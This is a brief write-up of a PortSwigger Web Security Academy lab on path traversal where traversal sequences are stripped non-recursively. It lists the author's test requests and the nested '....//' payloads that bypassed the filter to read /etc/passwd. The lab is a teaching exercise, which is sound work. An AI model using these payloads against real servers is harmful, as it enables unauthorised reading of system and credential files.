> **Platform:** PortSwigger Web Security Academy  
> **Module:** Path Traversal
> **Lab:** File path traversal, traversal sequences stripped non-recursively
> **Link:** https://portswigger.net/web-security/file-path-traversal/lab-sequences-stripped-non-recursively
> **Goal:** Exploit a path traversal vulnerability by using nested sequences.
---

## Methodology
1. I identified the possible vulnerable endpoint.
```
/image?filename=25.jpg
```
2. Tested parent and root path traversal vulnerabilities onthe endpoint.
```
/image?filename=/etc/passwd
/image?filename=../etc/passwd
/image?filename=../../etc/passwd
/image?filename=../../../etc/passwd
```
All returned `400 Bad Request`.
3. Used nested paths in the query
```
/image?filename=....//etc/passwd
/image?filename=....//....//etc/passwd
/image?filename=....//....//....//etc/passwd
```
The last query returned a `200 OK` response.

![Successful Traversal](images/1.png)
